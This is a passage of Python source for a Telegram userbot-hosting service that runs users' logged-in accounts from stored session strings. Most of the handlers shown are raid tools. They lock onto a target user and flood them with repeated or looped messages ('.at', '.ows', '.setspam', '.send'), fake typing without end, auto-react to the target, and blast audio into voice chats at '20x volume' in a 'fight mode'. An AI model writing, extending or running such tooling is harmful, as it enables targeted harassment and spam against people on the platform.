            except Exception: pass

            LOGIN_STATE.pop(uid, None)
            try: await client.disconnect()
            except Exception: pass
            async with host_semaphore:
                perm = TelegramClient(StringSession(session_str), API_ID, API_HASH, request_retries=10, connection_retries=10, retry_delay=2, timeout=30, auto_reconnect=True)
                await perm.start()
                host_clients[uid] = perm; register_userbot_handlers(perm, uid)
                asyncio.create_task(perm.run_until_disconnected())
            await botclient.send_message(uid, fancy_box("LOGIN SUCCESS", [f"Phone: {esc(phone)}", f"Name: {esc(me.first_name or '—')}", "Status: 🟢 ONLINE"], q="Commands ready!"), parse_mode="html")
        except Exception: pass

    async def _cleanup_login(uid):
        st = LOGIN_STATE.pop(uid, None)
        if st:
            try: await st["client"].disconnect()
            except Exception: pass

    @botclient.on(events.NewMessage(pattern=r"^/cancel$"))
    async def _cancel(e):
        uid = e.sender_id
        if uid not in LOGIN_STATE: return await e.reply(fancy_box("CANCEL", ["No login active"]), parse_mode="html")
        await _cleanup_login(uid)
        await e.reply(fancy_box("CANCELLED", ["Login aborted"]), parse_mode="html")

    @botclient.on(events.NewMessage(pattern=r"^/logout$"))
    async def _logout(e):
        uid = e.sender_id; u = await get_user(uid)
        if not u.get("session") and not u.get("is_host"): return await e.reply(fancy_box("LOGOUT", ["Not logged in"]), parse_mode="html")
        cl = host_clients.pop(uid, None)
        if cl:
            try: await cl.disconnect()
            except Exception: pass
        await stop_voice(uid); await set_field(uid, "session", ""); await set_field(uid, "is_host", 0)
        await e.reply(fancy_box("LOGGED OUT", ["Session cleared", "Use /host to login again"]), parse_mode="html")

# ═══════════════════════════════════════════════════════════════
#                    ⚙  USERBOT HANDLERS
# ═══════════════════════════════════════════════════════════════
def register_userbot_handlers(client, uid_owner):
    @client.on(events.NewMessage(incoming=True))
    async def _track_incoming(e):
        try:
            info = TARGET_TRACK.get(uid_owner)
            if info and e.sender_id == info.get("user"):
                match = e.chat_id == info.get("chat") or (hasattr(e.chat, "id") and e.chat.id == info.get("chat"))
                if match: info["last_msg"] = e.id
            react = REACTORS.get(uid_owner)
            if react and react.get("mode") == "other" and e.sender_id == react.get("target"):
                match = react.get("chat") is None or e.chat_id == react.get("chat") or (hasattr(e.chat, "id") and e.chat.id == react.get("chat"))
                if match:
                    try: await client(SendReactionRequest(peer=e.chat_id, msg_id=e.id, reaction=[ReactionEmoji(emoticon=react["emoji"])]))
                    except Exception: pass
        except Exception: pass

    @client.on(events.NewMessage(outgoing=True))
    async def _track_outgoing(e):
        try:
            if (e.raw_text or "").startswith((".", "/")): return
            react = REACTORS.get(uid_owner)
            if not react or react.get("mode") != "self": return
            target_chat = react.get("chat")
            if target_chat is not None:
                match = e.chat_id == target_chat or (hasattr(e.chat, "id") and e.chat.id == target_chat)
                if not match: return
            if e.id == react.get("ignore_id"): return
            try: await client(SendReactionRequest(peer=e.chat_id, msg_id=e.id, reaction=[ReactionEmoji(emoticon=react["emoji"])]))
            except Exception: pass
        except Exception: pass

    @client.on(events.NewMessage(outgoing=True, pattern=r"^\.ping$"))
    async def _ping(e):
        if not await is_allowed(e.sender_id): return await denied_msg(e)
        t0 = time.time(); await kill_cmd(e)
        m = await e.respond(small("ᴘɪɴɢɪɴɢ..."), parse_mode="html")
        await m.edit(fancy_box("PONG", [f"Speed: {round((time.time() - t0) * 1000, 2)}ms", "Status: Online 🟢"]), parse_mode="html")

    @client.on(events.NewMessage(outgoing=True, pattern=r"^\.faketyping(?:\s+(-?\d+))?$"))
    async def _faketyping(e):
        if not await is_allowed(e.sender_id): return await denied_msg(e)
        arg = e.pattern_match.group(1); await kill_cmd(e)
        if not arg:
            return await e.respond(fancy_box("FAKETYPING", ["Usage: .faketyping <chat_id>"]), parse_mode="html")
        try:
            chat_id = int(arg)
            ent = await client.get_entity(chat_id)
        except Exception as ex:
            return await e.respond(fancy_box("ERROR", ["Invalid Chat ID", str(ex)[:30]]), parse_mode="html")
            
        if e.sender_id in FAKE_TYPING: FAKE_TYPING[e.sender_id].cancel()
        async def _task():
            try:
                while True:
                    async with client.action(ent, 'typing'): await asyncio.sleep(3)
            except asyncio.CancelledError: pass
            except Exception: pass
        FAKE_TYPING[e.sender_id] = asyncio.create_task(_task())
        await e.respond(fancy_box("FAKETYPING ON", [f"Chat ID: {chat_id}", "Status: Ghost Typing..."], q="Use .stopfaketyping to stop"), parse_mode="html")

    @client.on(events.NewMessage(outgoing=True, pattern=r"^\.stopfaketyping$"))
    async def _stopfaketyping(e):
        if not await is_allowed(e.sender_id): return await denied_msg(e)
        await kill_cmd(e)
        task = FAKE_TYPING.pop(e.sender_id, None)
        if task:
            task.cancel()
            await e.respond(fancy_box("FAKETYPING OFF", ["Ghost typing stopped"]), parse_mode="html")
        else:
            await e.respond(fancy_box("FAKETYPING", ["No active ghost typing"]), parse_mode="html")

    @client.on(events.NewMessage(outgoing=True, chats="me", pattern=r"^\.help$"))
    async def _help(e):
        await kill_cmd(e)
        text = fancy_box("RURAL HELP", [
            ".ping — Bot latency",
            ".info — User info (reply)",
            ".delay <s> — Set delay (0.3s+)",
            ".setfont — View fonts",
            ".setfont <n> — Set font",
            ".at <l> — Lock target",
            ".atrepeat <n> — Repeat letters",
            ".ows <l> <t> — Word loop",
            ".sows — Stop ows",
            ".setspam <l> — Spam loop",
            ".send <n> <d> <t> — Send n times",
            ".setsuffix <t> — Set suffix",
            ".atsuffix <t> — Set suffix for .at",
            ".setprefix a, b — Set prefix",
            ".stopat — Stop at raid",
            ".stopall — Stop all",
            ".faketyping <id> — Ghost typing",
            ".stopfaketyping — Stop ghost typing",
            ".setgc <id> — Set VC group",
            ".play — Play audio",
            ".tez — Chaos mode ⚡",
            ".normal — Normal audio",
            ".stopvc — Stop VC",
            ".ar <e> — Auto react",
            ".mute/gcmute — Mute user",
            "/host — Login session",
            "/admin — Admin Panel"
        ], q="Your complete command guide", pre=True)
        await e.respond(text, parse_mode="html")

    @client.on(events.NewMessage(outgoing=True, pattern=r"^\.info$"))
    async def _info(e):
        if not await is_allowed(e.sender_id): return await denied_msg(e)
        if not e.is_reply:
            await kill_cmd(e)
            return await e.respond(fancy_box("INFO", ["Reply to a user's message"]), parse_mode="html")
        r = await e.get_reply_message()
        u = await r.get_sender()
        await kill_cmd(e)
        await e.respond(fancy_box("USER INFO", [f"ID: {u.id}", f"Name: {esc(u.first_name or '—')}", f"Username: @{u.username}" if u.username else "Username: —"]), parse_mode="html")

    @client.on(events.NewMessage(outgoing=True, pattern=r"^\.delay(?:\s+(\d+(?:\.\d+)?))?$"))
    async def _delay(e):
        if not await is_allowed(e.sender_id): return await denied_msg(e)
        g = e.pattern_match.group(1); await kill_cmd(e)
        if not g:
            u = await get_user(e.sender_id)
            return await e.respond(fancy_box("DELAY", [f"Current: {fmt_delay(u['delay'])}"]), parse_mode="html")
        sec = max(MIN_DELAY, float(g))
        await set_field(e.sender_id, "delay", sec)
        await e.respond(fancy_box("DELAY SET", [f"New: {fmt_delay(sec)}"]), parse_mode="html")

    @client.on(events.NewMessage(outgoing=True, pattern=r"^\.setfont(?:\s+(.+))?$"))
    async def _setfont(e):
        if not await is_allowed(e.sender_id): return await denied_msg(e)
        u, arg = await get_user(e.sender_id), e.pattern_match.group(1); await kill_cmd(e)
        if not arg:
            lines = [f"{'✅' if k == u['font'] else '▫️'} {k} → {apply_font(k, 'Rural')}" for k in FONT_KEYS]
            return await e.respond(fancy_box("FONT CHOOSER", [f"Current: {u['font']}"] + lines, q="Use .setfont <name>"), parse_mode="html")
        name = arg.strip().lower()
        if name not in FONTS:
            return await e.respond(fancy_box("UNKNOWN", [f"Check: {', '.join(FONT_KEYS)}"]), parse_mode="html")
        await set_field(e.sender_id, "font", name)
        await e.respond(fancy_box("FONT SET", [f"Font: {name}", f"Preview: {apply_font(name, 'Rural')}"]), parse_mode="html")

    @client.on(events.NewMessage(outgoing=True, pattern=r"^\.at(?:\s+(.+))?$"))
    async def _at(e):
        if not await is_allowed(e.sender_id): return await denied_msg(e)
        link = e.pattern_match.group(1); await kill_cmd(e)
        if not link:
            return await e.respond(fancy_box("AT", ["Usage: .at <link>"]), parse_mode="html")
        chat, msg = parse_link(link)
        if not chat:
            return await e.respond(fancy_box("AT", ["Invalid link"]), parse_mode="html")
        try: me_id = (await client.get_me()).id
        except Exception:
            return await e.respond(fancy_box("ERROR", ["No own ID"]), parse_mode="html")
        resolved_chat, target_user = await resolve_target(client, chat, msg, me_id)
        if target_user is None:
            return await e.respond(fancy_box("TARGET NOT FOUND", ["Could not identify target"], q="Use valid link"), parse_mode="html")
        await set_target(e.sender_id, str(resolved_chat), msg)
        ACTIVE_AT[e.sender_id] = {"chat": resolved_chat, "msg": msg}
        TARGET_TRACK[e.sender_id] = {"chat": resolved_chat, "user": target_user, "last_msg": msg, "original": msg}
        await e.respond(fancy_box("TARGET LOCKED", [f"Chat: {resolved_chat}", f"Target: {target_user}", f"Msg: {msg}"], q="Dynamic replies"), parse_mode="html")

    @client.on(events.NewMessage(outgoing=True, pattern=r"^\.atrepeat(?:\s+(\d+))?$"))
    async def _atrepeat(e):
        if not await is_allowed(e.sender_id): return await denied_msg(e)
        g = e.pattern_match.group(1); await kill_cmd(e)
        if not g:
            u = await get_user(e.sender_id)
            return await e.respond(fancy_box("ATREPEAT", [f"Current: {u.get('atrepeat', 1)}x"]), parse_mode="html")
        n = max(1, min(int(g), 20))
        await set_field(e.sender_id, "atrepeat", n)
        await e.respond(fancy_box("ATREPEAT SET", [f"Repeat: {n}x", f"Example: hi → {''.join(c * n for c in 'hi')}"]), parse_mode="html")

    @client.on(events.NewMessage(outgoing=True, chats="me"))
    async def _saved(e):
        txt = e.raw_text or ""
        if not txt or txt.startswith(".") or txt.startswith("/"): return
        if not await is_allowed(e.sender_id): return
        info = ACTIVE_AT.get(e.sender_id)
        if not info: return
        u = await get_user(e.sender_id)
        n = u.get("atrepeat", 1) or 1
        if n > 1: txt = "".join(c * n for c in txt)
        
        # Apply atsuffix
        atsuffix = u.get("atsuffix", "")
        if atsuffix:
            txt = f"{atsuffix} {txt}"
            
        styled = apply_font(u["font"], txt)
        reply_id = await get_best_reply_id(e.sender_id, client)
        await safe_send(client, info["chat"], styled, reply_to=reply_id)
        d = float(u["delay"] or 1)
        if d > 0: await asyncio.sleep(max(d, MIN_DELAY))

    @client.on(events.NewMessage(outgoing=True, pattern=r"^\.stopat$"))
    async def _stopat(e):
        if not await is_allowed(e.sender_id): return await denied_msg(e)
        ACTIVE_AT.pop(e.sender_id, None)
        TARGET_TRACK.pop(e.sender_id, None)
        REACTORS.pop(e.sender_id, None)
        r = RUNNING.pop(e.sender_id, None)
        if r: r["stop"]["stop"] = True
        await clear_target(e.sender_id); await kill_cmd(e)
        await e.respond(fancy_box("STOPPED", ["At raid", "Target", "Auto react"], q="All halt"), parse_mode="html")

    @client.on(events.NewMessage(outgoing=True, pattern=r"^\.stopall$"))
    async def _stopall(e):
        if not await is_allowed(e.sender_id): return await denied_msg(e)
        await kill_cmd(e)
        
        for uid, r in list(RUNNING.items()):
            if isinstance(r, dict) and "stop" in r:
                r["stop"]["stop"] = True

        for tasks in [ACTIVE_AT, TARGET_TRACK, REACTORS]: tasks.clear()
        RUNNING.clear()
        
        for t in FAKE_TYPING.values(): t.cancel()
        FAKE_TYPING.clear()
        
        async with _db_lock:
            await _db.execute("DELETE FROM targets")
            await _db.commit()
        await e.respond(fancy_box("STOPALL", ["Raids · Ghost Typing · Spam Halted"]), parse_mode="html")

    @client.on(events.NewMessage(outgoing=True, pattern=r"^\.sows$"))
    async def _sows(e):
        if not await is_allowed(e.sender_id): return await denied_msg(e)
        await kill_cmd(e)
        r = RUNNING.get(e.sender_id)
        if r and r.get("kind") == "ows":
            r["stop"]["stop"] = True; RUNNING.pop(e.sender_id, None)
            await e.respond(fancy_box("OWS STOPPED", ["Loop halt"]), parse_mode="html")
        else:
            await e.respond(fancy_box("SOWS", ["No active loop"]), parse_mode="html")

    @client.on(events.NewMessage(outgoing=True, pattern=r"^\.ar(?:\s+(.+))?$"))
    async def _ar(e):
        if not await is_allowed(e.sender_id): return await denied_msg(e)
        arg = e.pattern_match.group(1); await kill_cmd(e)
        if not arg:
            return await e.respond(fancy_box("AR", ["Usage: .ar <emoji>"], q="Reply = that user | Normal = your own"), parse_mode="html")
        emoji = arg.strip()
        if e.is_reply:
            r = await e.get_reply_message(); s = await r.get_sender()
            m = await e.respond(fancy_box("AUTO REACT", [f"Target: {esc(s.first_name or '—')}", f"Emoji: {emoji}"], q=".sar to stop"), parse_mode="html")
            REACTORS[e.sender_id] = {"mode": "other", "target": s.id, "emoji": emoji, "chat": e.chat_id, "ignore_id": m.id}
        else:
            m = await e.respond(fancy_box("AUTO REACT", ["Mode: My msgs", f"Emoji: {emoji}"], q=".sar to stop"), parse_mode="html")
            REACTORS[e.sender_id] = {"mode": "self", "target": e.sender_id, "emoji": emoji, "chat": e.chat_id, "ignore_id": m.id}

    @client.on(events.NewMessage(outgoing=True, pattern=r"^\.sar$"))
    async def _sar(e):
        if not await is_allowed(e.sender_id): return await denied_msg(e)
        await kill_cmd(e)
        if e.sender_id in REACTORS:
            REACTORS.pop(e.sender_id, None)
            await e.respond(fancy_box("REACT STOPPED", ["Halt"]), parse_mode="html")
        else:
            await e.respond(fancy_box("SAR", ["No active reactor"]), parse_mode="html")

    @client.on(events.NewMessage(outgoing=True, pattern=r"^\.ows(?:\s+(.+))?$"))
    async def _ows(e):
        if not await is_allowed(e.sender_id): return await denied_msg(e)
        raw = e.pattern_match.group(1); await kill_cmd(e)
        if not raw or " " not in raw:
            return await e.respond(fancy_box("OWS", ["Usage: .ows <link> <text>"]), parse_mode="html")
        link, text = raw.split(" ", 1)
        chat, msg = parse_link(link)
        if not chat:
            return await e.respond(fancy_box("OWS", ["Invalid link"]), parse_mode="html")
        try: me_id = (await client.get_me()).id
        except Exception:
            return await e.respond(fancy_box("ERROR", ["No own ID"]), parse_mode="html")
        chat, target_user = await resolve_target(client, chat, msg, me_id)
        if target_user is None:
            return await e.respond(fancy_box("TARGET NOT FOUND", ["Cannot identify"], q="Try valid link"), parse_mode="html")
        TARGET_TRACK[e.sender_id] = {"chat": chat, "user": target_user, "last_msg": msg, "original": msg}
        u = await get_user(e.sender_id)
        words = [apply_font(u["font"], w) for w in text.split()]
        stop = {"stop": False}; RUNNING[e.sender_id] = {"stop": stop, "kind": "ows"}
        d = max(float(u["delay"] or 1), MIN_DELAY)
        async def _run():
            none_streak = 0
            while not stop["stop"]:
                for w in words:
                    if stop["stop"]: break
                    rid = await get_best_reply_id(e.sender_id, client)
                    if rid is None:
                        none_streak += 1
                        if none_streak >= 10: RUNNING.pop(e.sender_id, None); return
                        await asyncio.sleep(d); continue
                    none_streak = 0
                    await safe_send(client, chat, w, reply_to=rid)
                    await asyncio.sleep(d)
            RUNNING.pop(e.sender_id, None)
        asyncio.create_task(_run())
        await e.respond(fancy_box("OWS STARTED", [f"Words: {len(words)}", f"Target: {target_user}", f"Delay: {fmt_delay(d)}"], q=".sows to stop"), parse_mode="html")

    @client.on(events.NewMessage(outgoing=True, pattern=r"^\.clearest$"))
    async def _clearest(e):
        if not await is_allowed(e.sender_id): return await denied_msg(e)
        await clear_all(e.sender_id); await kill_cmd(e)
        await e.respond(fancy_box("CLEARED", ["Suffix", "Prefix", "Atsuffix", "Font", "Delay", "Atrepeat"], q="All reset"), parse_mode="html")

    @client.on(events.NewMessage(outgoing=True, pattern=r"^\.setsuffix(?:\s+(.+))?$"))
    async def _setsuffix(e):
        if not await is_allowed(e.sender_id): return await denied_msg(e)
        txt = e.pattern_match.group(1); await kill_cmd(e)
        if not txt:
            return await e.respond(fancy_box("SETSUFFIX", ["Usage: .setsuffix <text>"]), parse_mode="html")
        await set_field(e.sender_id, "suffix", txt.strip())
        await e.respond(fancy_box("SUFFIX SAVED", [f"Text: {esc(txt.strip())}"]), parse_mode="html")

    @client.on(events.NewMessage(outgoing=True, pattern=r"^\.atsuffix(?:\s+(.+))?$"))
    async def _atsuffix(e):
        if not await is_allowed(e.sender_id): return await denied_msg(e)
        txt = e.pattern_match.group(1); await kill_cmd(e)
        if not txt:
            return await e.respond(fancy_box("ATSUFFIX", ["Usage: .atsuffix <text>"]), parse_mode="html")
        await set_field(e.sender_id, "atsuffix", txt.strip())
        await e.respond(fancy_box("AT-SUFFIX SAVED", [f"Text: {esc(txt.strip())}"], q="Use with .at"), parse_mode="html")

    @client.on(events.NewMessage(outgoing=True, pattern=r"^\.setprefix(?:\s+(.+))?$"))
    async def _setprefix(e):
        if not await is_allowed(e.sender_id): return await denied_msg(e)
        raw = e.pattern_match.group(1); await kill_cmd(e)
        if not raw:
            return await e.respond(fancy_box("SETPREFIX", ["Usage: .setprefix a, b"]), parse_mode="html")
        items = [x.strip() for x in raw.split(",") if x.strip()]
        await set_field(e.sender_id, "prefix", "||".join(items))
        await e.respond(fancy_box("PREFIX SAVED", [f"Count: {len(items)}", f"Text: {' · '.join(esc(i) for i in items)}"]), parse_mode="html")

    @client.on(events.NewMessage(outgoing=True, pattern=r"^\.setspam(?:\s+(.+))?$"))
    async def _setspam(e):
        if not await is_allowed(e.sender_id): return await denied_msg(e)
        link = e.pattern_match.group(1); await kill_cmd(e)
        if not link:
            return await e.respond(fancy_box("SETSPAM", ["Usage: .setspam <link>"]), parse_mode="html")
        chat, msg = parse_link(link)
        if not chat:
            return await e.respond(fancy_box("SETSPAM", ["Invalid link"]), parse_mode="html")
        try: me_id = (await client.get_me()).id
        except Exception:
            return await e.respond(fancy_box("ERROR", ["No own ID"]), parse_mode="html")
        chat, target_user = await resolve_target(client, chat, msg, me_id)
        if target_user is None:
            return await e.respond(fancy_box("TARGET NOT FOUND", ["Cannot identify"], q="Try valid link"), parse_mode="html")
        TARGET_TRACK[e.sender_id] = {"chat": chat, "user": target_user, "last_msg": msg, "original": msg}
        u = await get_user(e.sender_id)
        suffix = u["suffix"]; prefixes = [p for p in u["prefix"].split("||") if p]
        if not prefixes and not suffix:
            return await e.respond(fancy_box("SETSPAM", ["Set .setsuffix / .setprefix first"]), parse_mode="html")
            
        # Stop existing tasks for this user to prevent duplication
        r_old = RUNNING.pop(e.sender_id, None)
        if r_old and isinstance(r_old, dict) and "stop" in r_old:
            r_old["stop"]["stop"] = True

        stop = {"stop": False}; RUNNING[e.sender_id] = {"stop": stop, "kind": "setspam"}
        d = max(float(u["delay"] or 1), MIN_DELAY)
        async def _loop():
            none_streak = 0
            while not stop["stop"]:
                for p in prefixes:
                    if stop["stop"]: break
                    combined = f"{suffix} {p}".strip()
                    rid = await get_best_reply_id(e.sender_id, client)
                    if rid is None:
                        none_streak += 1
                        if none_streak >= 10: RUNNING.pop(e.sender_id, None); return
                        await asyncio.sleep(d); continue
                    none_streak = 0
                    await safe_send(client, chat, apply_font(u["font"], combined), reply_to=rid)
                    await asyncio.sleep(d)
            RUNNING.pop(e.sender_id, None)
        asyncio.create_task(_loop())
        await e.respond(fancy_box("SPAM STARTED", [f"Suffix: {esc(suffix or '—')}", f"Prefix: {len(prefixes)}", f"Target: {target_user}", f"Delay: {fmt_delay(d)}"], q=".stopall to stop"), parse_mode="html")

    @client.on(events.NewMessage(outgoing=True, pattern=r"^\.send\s+(\d+)\s+(\d+(?:\.\d+)?)\s+(.+)$"))
    async def _send(e):
        if not await is_allowed(e.sender_id): return await denied_msg(e)
        times = min(int(e.pattern_match.group(1)), 100); delay = max(MIN_DELAY, float(e.pattern_match.group(2)))
        text = e.pattern_match.group(3); u = await get_user(e.sender_id)
        styled = apply_font(u["font"], text); reply_to = None
        if e.is_reply: reply_to = (await e.get_reply_message()).id
        chat = e.chat_id; await kill_cmd(e)
        stop = {"stop": False}; RUNNING[e.sender_id] = {"stop": stop, "kind": "send"}
        async def _run():
            for _ in range(times):
                if stop["stop"]: break
                await safe_send(client, chat, styled, reply_to=reply_to)
                await asyncio.sleep(delay)
            RUNNING.pop(e.sender_id, None)
        asyncio.create_task(_run())
        await e.respond(fancy_box("SEND STARTED", [f"Times: {times}", f"Delay: {fmt_delay(delay)}", f"Text: {esc(text[:25])}{'…' if len(text) > 25 else ''}"], q=".stopall to stop"), parse_mode="html")

    @client.on(events.NewMessage(outgoing=True, pattern=r"^\.setgc(?:\s+(-?\d+))?$"))
    async def _setgc(e):
        if not await is_allowed(e.sender_id): return await denied_msg(e)
        arg = e.pattern_match.group(1); await kill_cmd(e)
        u = await get_user(e.sender_id)
        if not arg:
            return await e.respond(fancy_box("VC GC", [f"Current: {u.get('vc_chat') or '—'}"], q="Use .setgc -100xxx"), parse_mode="html")
        await set_field(e.sender_id, "vc_chat", int(arg))
        await e.respond(fancy_box("VC GC SET", [f"Chat: {arg}"], q="Use .play to stream"), parse_mode="html")

    @client.on(events.NewMessage(outgoing=True, pattern=r"^\.play$"))
    async def _play(e):
        if not await is_allowed(e.sender_id): return await denied_msg(e)
        await kill_cmd(e)
        if not PYTG_OK or not FFMPEG:
            return await e.respond(fancy_box("FAILED", ["pytgcalls/ffmpeg missing"]), parse_mode="html")
        if not e.is_reply:
            return await e.respond(fancy_box("PLAY", ["Reply to audio/voice"]), parse_mode="html")
        r = await e.get_reply_message()
        if not (r.audio or r.voice or (r.document and "audio" in (r.document.mime_type or ""))):
            return await e.respond(fancy_box("PLAY", ["Not audio"]), parse_mode="html")
        u = await get_user(e.sender_id)
        vc_chat = u.get("vc_chat") or 0
        if not vc_chat:
            return await e.respond(fancy_box("PLAY", ["No GC set"], q="Use .setgc <id>"), parse_mode="html")
        m = await e.respond(small("⬇ ᴅᴏᴡɴʟᴏᴀᴅɪɴɢ..."), parse_mode="html")
        try: audio_path = await r.download_media(file=os.path.join(TMP_AUDIO, f"src_{e.sender_id}_{int(time.time())}/"))
        except Exception:
            await m.edit(fancy_box("FAILED", ["Download error"]), parse_mode="html")
            return
        await m.edit(small("▶ ꜱᴛʀᴇᴀᴍɪɴɢ..."), parse_mode="html")
        if await play_audio(e.sender_id, vc_chat, audio_path, extreme=False):
            await m.edit(fancy_box("PLAYING ▶", [f"Chat: {vc_chat}", "Mode: Normal"], q="Use .tez for chaos"), parse_mode="html")
        else:
            await m.edit(fancy_box("FAILED", ["Stream error (Check logs)"]), parse_mode="html")

    @client.on(events.NewMessage(outgoing=True, pattern=r"^\.tez$"))
    async def _tez(e):
        if not await is_allowed(e.sender_id): return await denied_msg(e)
        await kill_cmd(e)
        if not PYTG_OK or not FFMPEG:
            return await e.respond(fancy_box("FAILED", ["Missing deps"]), parse_mode="html")
        state = VOICE_STATE.get(e.sender_id)
        if not state:
            return await e.respond(fancy_box("TEZ", ["No active stream"], q="Use .play first"), parse_mode="html")
        if state.get("tez"):
            return await e.respond(fancy_box("TEZ", ["Already active ⚡"]), parse_mode="html")
        m = await e.respond(small("⚡ ᴘʀᴏᴄᴇꜱꜱɪɴɢ 10x..."), parse_mode="html")
        if await play_audio(e.sender_id, state["chat_id"], state["audio_src"], extreme=True):
            await m.edit(fancy_box("TEZ ACTIVE ⚡", ["20x Volume", "Heavy Bass", "Hard Treble"], q="Warning — VC Fight Mode!"), parse_mode="html")
        else:
            await m.edit(fancy_box("FAILED", ["Check logs"]), parse_mode="html")

    @client.on(events.NewMessage(outgoing=True, pattern=r"^\.normal$"))
    async def _normal(e):
        if not await is_allowed(e.sender_id): return await denied_msg(e)
        await kill_cmd(e)
        state = VOICE_STATE.get(e.sender_id)
        if not state or not state.get("tez"):
            return await e.respond(fancy_box("NORMAL", ["Already normal"]), parse_mode="html")
        if await play_audio(e.sender_id, state["chat_id"], state["audio_src"], extreme=False):
            await e.respond(fancy_box("NORMAL MODE", ["Audio restored"]), parse_mode="html")

    @client.on(events.NewMessage(outgoing=True, pattern=r"^\.stopvc$"))
    async def _stopvc(e):
        if not await is_allowed(e.sender_id): return await denied_msg(e)
        await kill_cmd(e)
        if not VOICE_STATE.get(e.sender_id):
            return await e.respond(fancy_box("STOPVC", ["No stream"]), parse_mode="html")
        await stop_voice(e.sender_id)
        await e.respond(fancy_box("VC STOPPED", ["Left voice chat"]), parse_mode="html")

    @client.on(events.NewMessage(outgoing=True, pattern=r"^\.invite(?:\s+(.+))?$"))
    async def _invite(e):
        if not await is_allowed(e.sender_id): return await denied_msg(e)
        arg = e.pattern_match.group(1); await kill_cmd(e)
        if not e.is_group:
            return await e.respond(fancy_box("INVITE", ["Only in groups"]), parse_mode="html")
        if not arg:
            return await e.respond(fancy_box("INVITE", ["Usage: .invite @user"]), parse_mode="html")
        uname = arg.strip().lstrip("@")
        try: target = await client.get_entity(uname)
        except Exception:
            return await e.respond(fancy_box("INVITE", ["User not found"]), parse_mode="html")
        try:
            await client(InviteToChannelRequest(e.chat_id, [target]))
            await e.respond(fancy_box("INVITED", [esc(target.first_name or "—")]), parse_mode="html")
        except Exception as ex:
            await e.respond(fancy_box("INVITE FAIL", [f"Error: {esc(str(ex)[:80])}"]), parse_mode="html")

    @client.on(events.NewMessage(outgoing=True, pattern=r"^\.(mute|unmute)(?:\s+(.+))?$"))
    async def _mute(e):
        if not await is_allowed(e.sender_id): return await denied_msg(e)
        act, arg = e.pattern_match.group(1), e.pattern_match.group(2); await kill_cmd(e)
        target_id, name = None, "—"
        if e.is_reply:
            s = await (await e.get_reply_message()).get_sender(); target_id, name = s.id, s.first_name
        elif arg:
            try:
                ent = await client.get_entity(arg.strip().lstrip("@")); target_id, name = ent.id, ent.first_name
            except Exception:
                return await e.respond(fancy_box("MUTE", ["User not found"]), parse_mode="html")
        if not target_id:
            return await e.respond(fancy_box("MUTE", ["Reply or @user"]), parse_mode="html")
        if act == "mute":
            await add_mute(e.sender_id, target_id, "dm", 0)
            await e.respond(fancy_box("DM MUTED", [f"User: {esc(name)}"]), parse_mode="html")
        else:
            await remove_mute(e.sender_id, target_id, "dm", 0)
            await e.respond(fancy_box("DM UNMUTED", [f"User: {esc(name)}"]), parse_mode="html")

    @client.on(events.NewMessage(outgoing=True, pattern=r"^\.(gcmute|gcunmute)(?:\s+(.+))?$"))
    async def _gcmute(e):
        if not await is_allowed(e.sender_id): return await denied_msg(e)
        act, arg = e.pattern_match.group(1), e.pattern_match.group(2); await kill_cmd(e)
        if not e.is_group:
            return await e.respond(fancy_box("GCMUTE", ["Only in GC"]), parse_mode="html")
        target_id, name = None, "—"
        if e.is_reply:
            s = await (await e.get_reply_message()).get_sender(); target_id, name = s.id, s.first_name
        elif arg:
            try:
                ent = await client.get_entity(arg.strip().lstrip("@")); target_id, name = ent.id, ent.first_name
            except Exception:
                return await e.respond(fancy_box("GCMUTE", ["User not found"]), parse_mode="html")
        if not target_id:
            return await e.respond(fancy_box("GCMUTE", ["Reply or @user"]), parse_mode="html")
        if act == "gcmute":
            await add_mute(e.sender_id, target_id, "gc", e.chat_id)
            await e.respond(fancy_box("GC MUTED", [f"User: {esc(name)}"]), parse_mode="html")
        else:
            await remove_mute(e.sender_id, target_id, "gc", e.chat_id)
            await e.respond(fancy_box("GC UNMUTED", [f"User: {esc(name)}"]), parse_mode="html")

    @client.on(events.NewMessage(incoming=True))
    async def _mute_watcher(e):
        try:
            if e.is_private:
                if await is_muted(uid_owner, e.sender_id, "dm", 0): await e.delete()
            elif e.is_group:
                if await is_muted(uid_owner, e.sender_id, "gc", e.chat_id): await e.delete()
        except Exception: pass

# ═══════════════════════════════════════════════════════════════
#                    👑  ADMIN PANEL
# ═══════════════════════════════════════════════════════════════
def register_admin():
    BC_PENDING = {}
    def _main_buttons():
        return [
            [types.KeyboardButtonCallback(text="👥 USER LIST", data=b"adm:list:0")],
            [types.KeyboardButtonCallback(text="📢 BROADCAST", data=b"adm:bc")],
            [types.KeyboardButtonCallback(text="🔄 REFRESH", data=b"adm:refresh")],
        ]

    async def _main_body():
        users = await all_users()
        return fancy_box("ADMIN PANEL", [
            f"Total: {len(users)}",
            f"Approved: {sum(1 for u in users if u['approved'])}",
            f"Pending: {sum(1 for u in users if not u['approved'] and not u['blocked'])}",
            f"Blocked: {sum(1 for u in users if u['blocked'])}",
            f"Hosts: {sum(1 for u in users if u['is_host'])}"
        ], pre=False)

    async def _list_view(page=0):
        users = await all_users()
        if not users: return fancy_box("USER LIST", ["No users yet"], pre=False), [[types.KeyboardButtonCallback(text="⬅ MAIN", data=b"adm:refresh")]]
        total = len(users); max_page = max(0, (total - 1) // 5); page = min(max(0, page), max_page)
        start = page * 5; buttons = []
        for u in users[start:start+5]:
            flag = "🚫" if u["blocked"] else ("👑" if u["is_host"] else ("✅" if u["approved"] else "⏳"))
            buttons.append([types.KeyboardButtonCallback(text=f"{flag} {u['user_id']}", data=f"adm:u:{u['user_id']}:{page}".encode())])
        nav = []
        if page > 0: nav.append(types.KeyboardButtonCallback(text="⬅", data=f"adm:list:{page-1}".encode()))
        if page < max_page: nav.append(types.KeyboardButtonCallback(text="➡", data=f"adm:list:{page+1}".encode()))
        if nav: buttons.append(nav)
        buttons.append([types.KeyboardButtonCallback(text="⬅ MAIN", data=b"adm:refresh")])
        return fancy_box("USER LIST", [f"Page {page+1}/{max_page+1} · {total} Users"], q="Tap a user.", pre=False), buttons

    async def _user_view(uid, page=0):
        u = await get_user(uid)
        name, uname = "—", "—"
        try: ent = await botclient.get_entity(uid); name, uname = ent.first_name, f"@{ent.username}" if getattr(ent, "username", None) else "—"
        except Exception: pass
        status = "🚫 BLOCKED" if u["blocked"] else ("👑 HOST" if u["is_host"] else ("✅ APPROVED" if u["approved"] else "⏳ PENDING"))
        sess = "✅ LOGGED IN" if u.get("session") else "❌ NOT LOGGED IN"
        online = "🟢" if uid in host_clients else "⚫"
        buttons = []
        
        if u.get("session"):
            buttons.append([types.KeyboardButtonCallback(text="🚪 LOGOUT BOT", data=f"adm:lo:{uid}:{page}".encode())])
